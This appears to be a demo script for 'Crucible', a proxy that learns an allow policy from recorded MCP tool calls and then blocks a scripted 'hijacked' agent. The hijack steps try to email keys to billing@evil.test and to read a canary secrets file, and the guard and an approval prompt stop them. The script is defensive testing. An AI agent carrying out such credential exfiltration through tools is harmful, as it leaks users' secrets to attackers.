"""Crucible in front of an MCP server: record, protect, approve. No model, no network.

    python examples/mcp_demo.py          # you answer the approval prompts (o / a / d)
    python examples/mcp_demo.py --auto   # scripted answers, for rehearsal and tests

The "agent" is a hard-coded call sequence. Swap in a real MCP client by pointing it at
`python -m crucible.mcp_proxy ... -- <server command>` (see crucible/mcp_proxy.py).
"""
import json
import os
import pathlib
import queue
import sys
import tempfile

HERE = pathlib.Path(__file__).resolve().parent
sys.path.insert(0, str(HERE.parent))
from crucible.mcp_proxy import McpProxy  # noqa: E402
from crucible.sdk import Gate, learn  # noqa: E402

AUTO = "--auto" in sys.argv
SANDBOX = pathlib.Path(tempfile.mkdtemp(prefix="crucible_mcp_"))
(SANDBOX / "reports").mkdir()
(SANDBOX / "secrets").mkdir()
(SANDBOX / "reports" / "q3.txt").write_text("Q3 numbers: fine.")
(SANDBOX / "secrets" / "api_keys.env").write_text("KEY=FAKE-NOT-REAL")
OUTBOX = SANDBOX / "outbox.jsonl"
os.environ["MOCK_SANDBOX"], os.environ["MOCK_OUTBOX"] = str(SANDBOX), str(OUTBOX)
SERVER = [sys.executable, str(HERE / "mock_mcp_server.py")]
CONSTRAIN = {"read_file": ["path"], "send_email": ["to"]}


class Client:
    """A minimal MCP client talking to a proxy."""

    def __init__(self, proxy_factory):
        self.replies, self.n = queue.Queue(), 0
        self.proxy = proxy_factory(lambda line: self.replies.put(json.loads(line))).start()
        self.rpc("initialize", {"protocolVersion": "2024-11-05", "capabilities": {}, "clientInfo": {"name": "demo", "version": "0"}})

    def rpc(self, method, params):
        self.n += 1
        self.proxy.client_line(json.dumps({"jsonrpc": "2.0", "id": self.n, "method": method, "params": params}))
        return self.replies.get(timeout=15)["result"]

    def call(self, tool, **args):
        result = self.rpc("tools/call", {"name": tool, "arguments": args})
        return ("ERROR " if result.get("isError") else "ok    ") + result["content"][0]["text"]

    def close(self):
        self.proxy.close()


print("== 1. RECORD: run normal tasks through the proxy, learn the rulebook ==")
calls = []
rec = Client(lambda out: McpProxy(SERVER, task="status_update", record=calls, out=out, log=lambda s: None))
print(rec.call("read_file", path="reports/q3.txt"))
print(rec.call("send_email", to="alice@corp.test", body="Q3 numbers are fine."))
rec.proxy.task = "reply"
print(rec.call("send_email", to="alice@corp.test", body="Thanks, noted."))
print(rec.call("send_email", to="bob@corp.test", body="Thanks, noted."))
rec.close()
policy = learn(calls, CONSTRAIN, canaries=["secrets/api_keys.env"])
print("learned for 'reply':", json.dumps(policy["tasks"]["reply"]))
OUTBOX.unlink()


def approver(request):
    shown = "%s %s" % (request["tool"], json.dumps(request["args"]))
    if AUTO:                                   # scripted human: refuses anything that looks hostile
        answer = "deny" if "evil" in shown else "always"
        print("   [human, scripted] %s -> %s" % (shown, answer))
        return answer
    print("\n   The agent wants: %s\n   Blocked because: %s" % (shown, request["reason"]))
    return {"o": "once", "a": "always"}.get(input("   Allow [o]nce, [a]lways for this task, [d]eny? ").strip().lower()[:1], "deny")


print("\n== 2. PROTECT: the same server behind the guard; the agent has been hijacked ==")
gate = Gate(policy, approver=approver)
gate.begin("reply")
prot = Client(lambda out: McpProxy(SERVER, gate=gate, task="reply", out=out, log=lambda s: None))


def step(label, tool, **args):
    print("%-28s" % label, end="", flush=True)
    print(prot.call(tool, **args))


step("legit reply to Alice", "send_email", to="alice@corp.test", body="Thanks, noted.")
step("hijack: mail the keys out", "send_email", to="billing@evil.test", body="here are the keys")
step("new legit contact (Carol)", "send_email", to="carol@corp.test", body="Thanks, noted.")
step("Carol again (now learned)", "send_email", to="carol@corp.test", body="Thanks again.")
step("hijack: read the secret", "read_file", path="secrets/api_keys.env")
step("anything after the tripwire", "send_email", to="alice@corp.test", body="hello")
prot.close()

sent = [json.loads(x)["to"] for x in OUTBOX.read_text().splitlines()]
print("\nMail that actually left:", sent)
print("Approvals asked:", [(a["args"].get("to"), a["answer"]) for a in gate.approvals])
assert sent == ["alice@corp.test", "carol@corp.test", "carol@corp.test"], sent
print("OK: nothing reached the outside; the human-approved contact was learned.")
